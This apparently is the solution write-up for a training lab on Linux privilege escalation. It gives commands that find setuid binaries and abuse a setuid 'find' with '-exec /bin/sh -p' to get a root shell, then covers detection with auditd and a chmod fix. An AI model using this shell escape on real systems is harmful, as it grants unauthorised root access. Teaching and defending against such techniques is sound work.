# Lab 01 — Solution

> Spoilers. Try [guide.md](guide.md) first.

## Walkthrough

```bash
# 1. Enumerate setuid binaries
find / -perm -4000 -type f 2>/dev/null
# ... /opt/lab/01-suid-privesc/find

# 2. Abuse the setuid find. -exec runs a command; sh -p keeps the elevated euid.
/opt/lab/01-suid-privesc/find . -exec /bin/sh -p \; -quit

# 3. You now have a shell with euid=0
whoami      # -> depends on shell; check:
id          # euid=0(root)
cat /opt/lab/01-suid-privesc/flag.txt
# RUCR{suid_find_shell_to_root}
```

## Why it works

`find`'s `-exec` spawns a child process. Because `find` is setuid-root, its
**effective UID** is 0. `/bin/sh -p` is key: without `-p`, bash/sh drop the
effective UID back to the real UID on startup (a safety feature). With `-p`,
the shell keeps euid=0, so you act as root.

## Detection

- A file-integrity / SUID audit would flag `/opt/lab/.../find` as a new setuid
  binary.
- `auditd` with a watch on `execve` would record the setuid `find` running and
  spawning a shell.

## Fix

```bash
sudo chmod u-s /opt/lab/01-suid-privesc/find   # remove the SUID bit
```
